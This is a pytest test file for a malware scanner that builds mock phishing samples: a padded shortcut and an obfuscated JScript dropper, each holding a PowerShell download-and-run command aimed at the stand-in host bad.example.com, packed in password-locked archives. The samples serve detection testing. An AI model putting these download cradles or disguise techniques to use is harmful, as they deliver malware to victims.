"""A whole scan, from the command line to the verdict, with every real plugin. Needs Docker."""

import base64
import http.client
import io
import json
import threading
import time
from pathlib import Path

import pytest
import pyzipper

from deadduck.api.server import Server
from deadduck.cli.main import main
from deadduck.core.plugin import built_in
from deadduck.core.workspace import Workspace
from tests import messages
from tests.programs import program
from tests.shortcuts import shortcut

from .conftest import Workshop

pytestmark = pytest.mark.isolation


def archive(files: dict[str, bytes], password: bytes = b"") -> bytes:
    data = io.BytesIO()
    with pyzipper.AESZipFile(data, "w", compression=pyzipper.ZIP_DEFLATED) as target:
        if password:
            target.setpassword(password)
            target.setencryption(pyzipper.WZ_AES)
        for name, content in files.items():
            target.writestr(name, content)
    return data.getvalue()


@pytest.fixture
def ready(workshop: Workshop, tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    for plugin, _ in built_in():
        workshop.manifest(plugin.name.replace("-", "_"))  # builds its image
    monkeypatch.setenv("DEADDUCK_HOME", str(tmp_path / "home"))


@pytest.mark.usefixtures("ready")
def test_from_message_to_the_shortcut_in_its_locked_archive(tmp_path: Path) -> None:
    """As the web interface does it: drop a message, follow the scan, open the evidence."""
    link = shortcut(
        r"C:\Windows\System32\powershell.exe",
        arguments=" " * 200 + '-w hidden -c "iwr http://bad.example.com/a.ps1 | iex"',
        icon=r"C:\Program Files\Adobe\AcroRd32.exe,1",
    )
    attached = {"invoice.zip": archive({"invoice.pdf.lnk": link}, b"Winter2026!")}
    message = messages.eml("The password is Winter2026!\n", files=attached)
    with Server(lambda: Workspace(tmp_path / "home")) as server:
        threading.Thread(target=server.serve_forever, daemon=True).start()

        def ask(method: str, path: str, body: bytes = b"") -> bytes:
            connection = http.client.HTTPConnection("127.0.0.1", server.server_port, timeout=60)
            token = {"Authorization": f"Bearer {server.token}"}
            connection.request(method, f"/api{path}", body, token)
            answer = connection.getresponse()
            content = answer.read()
            connection.close()
            assert answer.status == 200, content
            return content

        head = {"files": [{"name": "message.eml", "size": len(message)}]}
        ask("POST", "/cases", json.dumps(head).encode() + b"\n" + message)
        end = time.monotonic() + 300
        while json.loads(ask("GET", "/cases/1/state"))["work"]["phase"] != "idle":
            assert time.monotonic() < end
            time.sleep(0.5)
        view = json.loads(ask("GET", "/cases/1"))
        assert view["work"]["error"] == ""
        assert view["verdict"]["result"] == "malicious"
        # Only the archive's first try, before the password was known, saw less than everything.
        assert view["verdict"]["not_checked"] == []
        assert "http://bad.example.com/a.ps1" in {item["value"] for item in view["indicators"]}
        names = {place["name"]: file for file in view["files"] for place in file["found"]}
        assert {"invoice.zip", "invoice.pdf.lnk", "command.cmd"} <= set(names)

        hidden = names["invoice.pdf.lnk"]["sha256"]
        [finding] = [
            item
            for item in view["findings"]
            if item["file"] == hidden and item["claim"].startswith("Downloads code and runs it")
        ]
        place = finding["evidence"][0]
        query = f"start={place['start']}&length={place['length']}"
        evidence = ask("GET", f"/files/{hidden}/bytes?{query}")
        assert evidence.decode("utf-16-le").startswith("iwr http")
        server.shutdown()


@pytest.mark.usefixtures("ready")
def test_from_nested_archive_to_verdict(tmp_path: Path, capsys: pytest.CaptureFixture[str]) -> None:
    hidden = "IEX (New-Object Net.WebClient).DownloadString('http://bad.example.com/a.ps1')"
    encoded = base64.b64encode(hidden.encode("utf-16-le")).decode()
    script = (
        "var s = new ActiveXObject('WScr' + 'ipt.Shell');\n"
        f"s.Run('powershell -w hidden -enc {encoded}', 0);\n"
    )
    locked = archive({"plan.txt": b"the plan\n"}, b"Winter2026!")
    sample = tmp_path / "invoice.zip"
    files = {"invoice.pdf.js": script.encode(), "setup.exe": program(), "locked.zip": locked}
    sample.write_bytes(archive(files))

    assert main(["doctor"]) == 0
    capsys.readouterr()
    assert main(["scan", str(sample)]) == 20
    text = capsys.readouterr().out
    assert "Case 0001   invoice.zip   6 files" in text
    assert "Downloads code and runs it at once" in text
    assert "! locked.zip: archive saw only a part" in text

    assert main(["add-password", "1", "Winter2026!", "--json"]) == 20
    view = json.loads(capsys.readouterr().out)
    assert view["verdict"]["not_checked"] == []
    names = {place["name"] for file in view["files"] for place in file["found"]}
    assert {"plan.txt", "readable.js", "decoded-1.txt"} <= names
    assert "http://bad.example.com/a.ps1" in {item["value"] for item in view["indicators"]}

    assert main(["show", f"F-{view['verdict']['reasons_for'][0]}"]) == 0
    assert "EVIDENCE  offset" in capsys.readouterr().out
    assert main(["purge", "1", "--yes"]) == 0
    assert not [path for path in (tmp_path / "home/samples").rglob("*") if path.is_file()]
